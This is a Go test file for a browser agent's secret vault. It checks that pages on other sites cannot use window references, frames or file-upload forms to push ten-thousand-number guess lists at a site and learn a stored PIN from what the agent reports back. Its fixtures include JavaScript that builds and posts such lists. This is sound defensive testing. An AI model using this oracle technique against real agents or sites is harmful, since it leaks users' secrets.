
// sec11Opened clicks target in tab and returns the tab that opened.
func sec11Opened(r *rig, tab, target string) string {
	r.t.Helper()
	before := sec11Tabs(r)
	r.must("click", `{"target":"`+target+`","tab":"`+tab+`","observe":"none"}`)
	deadline := time.Now().Add(10 * time.Second)
	for {
		for _, id := range sec11Tabs(r) {
			if !slicesContains(before, id) {
				return id
			}
		}
		if time.Now().After(deadline) {
			r.t.Fatalf("no tab opened after the click on %s in %s", target, tab)
		}
		time.Sleep(100 * time.Millisecond)
	}
}

func slicesContains(ss []string, s string) bool {
	for _, x := range ss {
		if x == s {
			return true
		}
	}
	return false
}

// sec11Looks reads tab in the ways that show its page, its address and what it sent, until
// one of them is withheld or all of them hold want. It returns what they answered and whether
// one was withheld. (read is left out: while a field of another tab holds the secret, raw
// reads are refused on every tab that can reach it, whatever the page shows.)
func sec11Looks(t *testing.T, r *rig, tab, want string) (outs []string, withheld bool) {
	t.Helper()
	deadline := time.Now().Add(10 * time.Second)
	r.call("tabs", `{"action":"switch","tab":"`+tab+`"}`) // the network log is listed for the tab the agent is on
	for {
		outs, withheld = nil, false
		seen, closed := true, false
		for _, call := range [][2]string{{"snapshot", `{"mode":"full","tab":"` + tab + `"}`},
			{"tabs", `{"action":"list"}`}, {"network", `{"action":"list","filter":{"scope":"session"}}`}} {
			text, res := r.call(call[0], call[1])
			outs = append(outs, text)
			withheld = withheld || hasCode(res, vault.CodeOutputWithheld)
			seen = seen && strings.Contains(text, want)
			closed = closed || codeOf(res) == "TAB_CLOSED"
		}
		if withheld || seen || closed || time.Now().After(deadline) {
			return outs, withheld
		}
		time.Sleep(200 * time.Millisecond)
	}
}

// A window that holds a reference to another window can send it to any address. A page of
// another site that opens the allowed site in a window, or that was opened by a tab which
// then moved on to the allowed site, can so put ten thousand candidates in the address of a
// page of the allowed site, which shows them in the tab's address, in the request and, where
// the site repeats what it was asked for, in its text. Those are the other site's words: with
// the value among them the result is withheld and a strike is recorded, and without it they
// are shown as written.
func TestReviewWindowSentByAnotherSiteAnswersNoGuess(t *testing.T) {
	r := startRigWith(t, func(o *runtime.Options) { o.Config.Secrets.GuessLimit = 0 })
	sec11Steer(r, "g1.test", "g2.test", "g3.test", "g4.test")
	r.must("open", `{"url":"https://app.test/agent-review/form"}`)
	r.must("fill", `{"target":"#pw","value":"<secret>PIN</secret>"}`)
	afterTyping()
	strikes := 0
	// send clicks the button that sends the other window on. The request that carries the list
	// is judged as it is sent: with the value in it, this call may be the one withheld, and the
	// tabs are closed before anything looks at them.
	sent := false
	send := func(what, kind, tab string) {
		t.Helper()
		text, res := r.call("click", `{"target":"#send","tab":"`+tab+`","observe":"none"}`)
		sent = hasCode(res, vault.CodeOutputWithheld)
		if res.IsError() && (kind != "hit" || !sent) {
			t.Fatalf("%s: sending the %s list: %s", what, kind, text)
		}
	}
	check := func(what, kind, tab string) {
		t.Helper()
		outs, withheld := sec11Looks(t, r, tab, sec11List(kind)[0])
		withheld = withheld || sent
		if kind != "hit" {
			for _, out := range outs {
				if withheld || strings.Contains(out, "[secret") || strings.Contains(out, "withheld") || !strings.Contains(out, sec11List(kind)[0]) {
					t.Fatalf("%s: a list without the value drew a reaction, or is not shown:\n%.500s", what, out)
				}
			}
			sec11Strikes(t, r, "PIN", strikes, what+", a list without the value")
			return
		}
		strikes++
		sec11Strikes(t, r, "PIN", strikes, what+", the list with the value")
		if !withheld {
			t.Errorf("%s: a list holding the value was not withheld:\n%.500s", what, outs[0])
		}
		for _, out := range append(outs, r.must("tabs", `{"action":"list"}`), r.must("network", `{"action":"list","filter":{"scope":"session"}}`)) {
			for _, bad := range []string{"[secret", reviewPIN, "73104427", "73104430"} {
				if strings.Contains(out, bad) {
					t.Errorf("%s: an answer to a list holding the value shows %q:\n%.500s", what, bad, out)
				}
			}
		}
		sec11Strikes(t, r, "PIN", strikes, what+", looking again")
	}

	// The other site opens the allowed site in a window and sends that window on.
	for i, kind := range []string{"miss", "hit"} {
		r.must("tabs", `{"action":"new","url":"https://`+[]string{"g1.test", "g2.test"}[i]+`/sec11/opener?k=`+kind+`"}`)
		opener := activeTab(r)
		win := sec11Opened(r, opener, "#go")
		r.must("wait", `{"for":"text","value":"No results for nothing","tab":"`+win+`","timeout_ms":10000}`)
		send("a window the other site opened", kind, opener)
		check("a window the other site opened", kind, win)
	}
	// The other site opens a window of its own, moves on to the allowed site, and is sent on
	// by the window it opened.
	for i, kind := range []string{"miss", "hit"} {
		r.must("tabs", `{"action":"new","url":"https://`+[]string{"g3.test", "g4.test"}[i]+`/sec11/parent?k=`+kind+`"}`)
		parent := activeTab(r)
		child := sec11Opened(r, parent, "#go")
		r.must("click", `{"target":"#on","tab":"`+parent+`","observe":"none"}`)
		r.must("wait", `{"for":"text","value":"No results for nothing","tab":"`+parent+`","timeout_ms":10000}`)
		send("a tab sent on by the window it opened", kind, child)
		check("a tab sent on by the window it opened", kind, parent)
	}
}

// A page holds the frames inside it and can send them anywhere: a page of another site that
// frames the allowed site and posts ten thousand candidates into the frame gets them repeated
// in the frame's text, under an address that tells nothing. The frame's text is the holding
// page's words as much as the allowed site's.
func TestReviewFrameSentByAnotherSiteAnswersNoGuess(t *testing.T) {
	r := startRigWith(t, func(o *runtime.Options) { o.Config.Secrets.GuessLimit = 0 })
	sec11Steer(r, "g1.test", "g2.test")
	r.must("open", `{"url":"https://app.test/agent-review/form"}`)
	r.must("fill", `{"target":"#pw","value":"<secret>PIN</secret>"}`)
	afterTyping()
	for i, kind := range []string{"miss", "hit"} {
		r.must("tabs", `{"action":"new","url":"https://`+[]string{"g1.test", "g2.test"}[i]+`/sec11/holder?k=`+kind+`"}`)
		tab := activeTab(r)
		r.must("wait", `{"for":"text","value":"No results for nothing","tab":"`+tab+`","timeout_ms":10000}`)
		// The request that carries the list into the frame is the holding page's own: with the
		// value in it, the call that started it may be the one that is withheld.
		if text, res := r.call("click", `{"target":"#send","tab":"`+tab+`","observe":"none"}`); res.IsError() && (kind != "hit" || !hasCode(res, vault.CodeOutputWithheld)) {
			t.Fatalf("sending the %s list into the frame: %s", kind, text)
		}
		first := sec11List(kind)[0]
		deadline := time.Now().Add(10 * time.Second)
		var snap string
		withheld := false
		for {
			text, res := r.call("snapshot", `{"mode":"full","tab":"`+tab+`"}`)
			snap, withheld = text, hasCode(res, vault.CodeOutputWithheld)
			if withheld || strings.Contains(text, first) || strikesOf(t, r, "PIN") > 0 || time.Now().After(deadline) {
				break
			}
			time.Sleep(200 * time.Millisecond)
		}
		if kind == "miss" {
			if withheld || !strings.Contains(snap, first) || strings.Contains(snap, "[secret") {
				t.Fatalf("a frame sent a list without the value:\n%.600s", snap)
			}
			if shot, res := r.call("screenshot", `{"tab":"`+tab+`"}`); res.IsError() {
				t.Errorf("a screenshot of a frame sent a list without the value: %s", shot)
			}
			noStrikes(t, r, "a frame sent a list without the value")
			continue
		}
		sec11Strikes(t, r, "PIN", 1, "a frame sent a list holding the value")
		for _, out := range []string{snap, r.must("tabs", `{"action":"list"}`), r.must("network", `{"action":"list","filter":{"scope":"session"}}`)} {
			for _, bad := range []string{"[secret", reviewPIN, "73104427", "73104430"} {
				if strings.Contains(out, bad) {
					t.Errorf("an answer about a frame sent a list holding the value shows %q:\n%.500s", bad, out)
				}
			}
		}
	}
}

// Windows that do not cost a strike. A window the allowed site opens on itself shows the
// value as a label, like the page that opened it. So does a page of the allowed site reached
// by an ordinary link in a new tab from another site: no reference is kept between the two
// windows, so the other site cannot send the new tab anywhere. A window that another site
// opened and kept a reference to is one that site can send anywhere: a stored value is not
// typed in it, which the refusal says before anything is typed, and nothing is counted.
func TestReviewWindowsOfTheAllowedSiteAndPlainLinks(t *testing.T) {
	r := startRig(t)
	sec11Steer(r, "portal.test")
	r.must("open", `{"url":"https://app.test/agent-review/form"}`)
	t1 := activeTab(r)
	r.must("fill", `{"target":"#pw","value":"<secret>PIN</secret>"}`)
	afterTyping()
	labelled := func(what, tab string) {
		t.Helper()
		deadline := time.Now().Add(10 * time.Second)
		for {
			snap := r.must("snapshot", `{"mode":"full","tab":"`+tab+`"}`)
			if strings.Contains(snap, "Your number: [secret:PIN]") {
				break
			}
			if time.Now().After(deadline) || strings.Contains(snap, "withheld") {
				t.Fatalf("%s: the value is not shown as a label:\n%.500s", what, snap)
			}
			time.Sleep(200 * time.Millisecond)
		}
		for _, call := range [][2]string{{"read", `{"tab":"` + tab + `"}`}, {"screenshot", `{"tab":"` + tab + `"}`}, {"tabs", `{"action":"list"}`},
			{"network", `{"action":"list","filter":{"scope":"session"}}`}} {
			if text, res := r.call(call[0], call[1]); res.IsError() || strings.Contains(text, "withheld") || strings.Contains(text, reviewPIN) {
				t.Errorf("%s: %s was withheld, or shows the value:\n%.400s", what, call[0], text)
			}
		}
		noStrikes(t, r, what)
	}
	// The allowed site's own page, and a window it opens on itself.
	r.must("open", `{"url":"https://app.test/sec11/settings","observe":"none"}`)
	labelled("the allowed site's own page", t1)
	labelled("a window the allowed site opened on itself", sec11Opened(r, t1, "#pop"))
	labelled("the page that opened that window", t1)

	// An ordinary link in a new tab from another site.
	r.must("tabs", `{"action":"new","url":"https://portal.test/sec11/portal"}`)
	portal := activeTab(r)
	linked := sec11Opened(r, portal, "#link")
	labelled("a page reached by an ordinary link from another site", linked)
	r.must("open", `{"url":"https://app.test/agent-review/form","observe":"none"}`)
	r.must("fill", `{"target":"#pw","value":"<secret>PIN</secret>","tab":"`+linked+`"}`)
	afterTyping()
	noStrikes(t, r, "typing in a tab reached by an ordinary link from another site")

	// A window the other site opened and kept a reference to.
	win := sec11Opened(r, portal, "#win")
	r.must("wait", `{"for":"element","value":"#pw","tab":"`+win+`","timeout_ms":10000}`)
	text, res := r.call("fill", `{"target":"#pw","value":"<secret>PIN</secret>","tab":"`+win+`"}`)
	if !hasCode(res, vault.CodeFrameDenied) || !strings.Contains(text, "portal.test") {
		t.Errorf("typing in a window another site opened and can send anywhere was answered with:\n%s", text)
	}
	if snap := r.must("snapshot", `{"mode":"full","tab":"`+win+`"}`); strings.Contains(snap, "[secret") || strings.Contains(snap, reviewPIN) {
		t.Errorf("the refused fill left something in the field:\n%.400s", snap)
	}
	noStrikes(t, r, "a refused fill in a window another site opened")
}

// A page that sends its own tab on is told by what it asks for, and that is judged as the
// request leaves. One thing nobody reads then: the files of a form, which the browser does not
// tell. A page of another site that posts a file holding ten thousand candidates to a page of
// the allowed site which shows what the file holds (a preview, an import) gets them repeated
// in that page's text and in the answer the network log keeps. They are the sender's words:
// with the value among them the result is withheld and a strike is recorded, whichever is
// looked at first; without it they are shown as written. After such a form the allowed site
// takes no stored secret in that tab, and takes it in a tab of its own.
func TestReviewFormNobodyReadAnswersNoGuess(t *testing.T) {
	r := startRigWith(t, func(o *runtime.Options) { o.Config.Secrets.GuessLimit = 0 })
	r.svcSite.HandleFunc("app.test", "POST /sec11/preview", func(w http.ResponseWriter, req *http.Request) {
		text := ""
		if f, _, err := req.FormFile("f"); err == nil {
			b, _ := io.ReadAll(io.LimitReader(f, 1<<20))
			f.Close()
			text = string(b)
		}
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Preview</title><h1>Preview</h1><p id="q">File holds %s</p>`, html.EscapeString(text))
	})
	hosts := []string{"g1.test", "g2.test", "g3.test"}
	for _, host := range hosts {
		r.svcSite.HandleFunc(host, "GET /sec11/uploader", func(w http.ResponseWriter, req *http.Request) {
			base, _ := strconv.Atoi(sec11List(req.URL.Query().Get("k"))[0])
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Uploader</title>
<form id="post" method="post" enctype="multipart/form-data" action="https://app.test/sec11/preview"><input type="file" name="f" id="f"></form>
<button id="send" type="button">Send</button>
<script>document.getElementById('send').onclick = () => { const dt = new DataTransfer();
  dt.items.add(new File([Array.from({length: 10000}, (_, i) => String(%d + i)).join(' ')], 'list.txt', {type: 'text/plain'}));
  document.getElementById('f').files = dt.files; document.getElementById('post').submit(); };</script>`, base)
		})
	}
	r.must("open", `{"url":"https://app.test/agent-review/form"}`)
	r.must("fill", `{"target":"#pw","value":"<secret>PIN</secret>"}`)
	afterTyping()
	posted := regexp.MustCompile(`(?m)^\s*(r\d+)\s+POST\s`)
	// answer returns what the network log shows of the form's request and of what answered it.
	answer := func(tab string) string {
		r.call("tabs", `{"action":"switch","tab":"`+tab+`"}`)
		list, _ := r.call("network", `{"action":"list","filter":{"scope":"session"}}`)
		out := list
		for _, m := range posted.FindAllStringSubmatch(list, -1) {
			body, _ := r.call("network", `{"action":"get","id":"`+m[1]+`","body":true}`)
			out += "\n" + body
		}
		return out
	}
	// page returns a snapshot of tab, and whether it was refused as withheld or because the
	// tab was closed after a strike.
	page := func(tab string) (string, bool) {
		text, res := r.call("snapshot", `{"mode":"full","tab":"`+tab+`"}`)
		return text, hasCode(res, vault.CodeOutputWithheld) || codeOf(res) == "TAB_CLOSED"
	}
	strikes := 0
	for i, c := range []struct{ kind, first string }{{"miss", "page"}, {"hit", "page"}, {"hit", "network"}} {
		r.must("tabs", `{"action":"new","url":"https://`+hosts[i]+`/sec11/uploader?k=`+c.kind+`"}`)
		tab := activeTab(r)
		if text, res := r.call("click", `{"target":"#send","tab":"`+tab+`","observe":"none"}`); res.IsError() && (c.kind != "hit" || !hasCode(res, vault.CodeOutputWithheld)) {
			t.Fatalf("sending the file with the %s list: %s", c.kind, text)
		}
		first := sec11List(c.kind)[0]
		if c.kind == "miss" {
			r.must("wait", `{"for":"text","value":"File holds `+first+`","tab":"`+tab+`","timeout_ms":10000}`)
			snap, withheld := page(tab)
			net := answer(tab)
			for _, out := range []string{snap, net} {
				if withheld || strings.Contains(out, "[secret") || strings.Contains(out, "withheld") || !strings.Contains(out, first) {
					t.Fatalf("a file without the value drew a reaction, or is not shown:\n%.600s", out)
				}
			}
			noStrikes(t, r, "a file without the value")
			// The allowed site takes no stored secret in this tab any more, and says why
			// before anything is typed; in a tab of its own it does.
			r.must("tabs", `{"action":"switch","tab":"`+tab+`"}`)
			r.must("open", `{"url":"https://app.test/agent-review/form"}`)
			if text, res := r.call("fill", `{"target":"#pw","value":"<secret>PIN</secret>","tab":"`+tab+`"}`); !hasCode(res, vault.CodeFrameDenied) || !strings.Contains(text, hosts[i]) {
				t.Errorf("typing in a tab whose site was sent a form nobody read: %s", text)
			}
			noStrikes(t, r, "a refused fill")
			r.must("tabs", `{"action":"new","url":"https://app.test/agent-review/form"}`)
			r.must("fill", `{"target":"#pw","value":"<secret>PIN</secret>"}`)
			afterTyping()
			noStrikes(t, r, "a fill in a tab of its own")
			continue
		}
		time.Sleep(1500 * time.Millisecond) // the page that answers the form has loaded
		var outs []string
		withheld := false
		if c.first == "page" {
			snap, w := page(tab)
			outs, withheld = append(outs, snap), w
		}
		outs = append(outs, answer(tab))
		strikes++
		sec11Strikes(t, r, "PIN", strikes, "a file holding the value, "+c.first+" first")
		if c.first == "page" && !withheld {
			t.Errorf("the page that repeats a file holding the value was answered with:\n%.500s", outs[0])
		}
		snap, _ := page(tab)
		for _, out := range append(outs, snap, answer(tab), r.must("tabs", `{"action":"list"}`)) {
			for _, bad := range []string{"[secret", reviewPIN, "73104427", "73104430"} {
				if strings.Contains(out, bad) {
					t.Errorf("%s first: an answer about a file holding the value shows %q:\n%.500s", c.first, bad, out)
				}
			}
		}
		sec11Strikes(t, r, "PIN", strikes, "a file holding the value, looking again")
	}
}
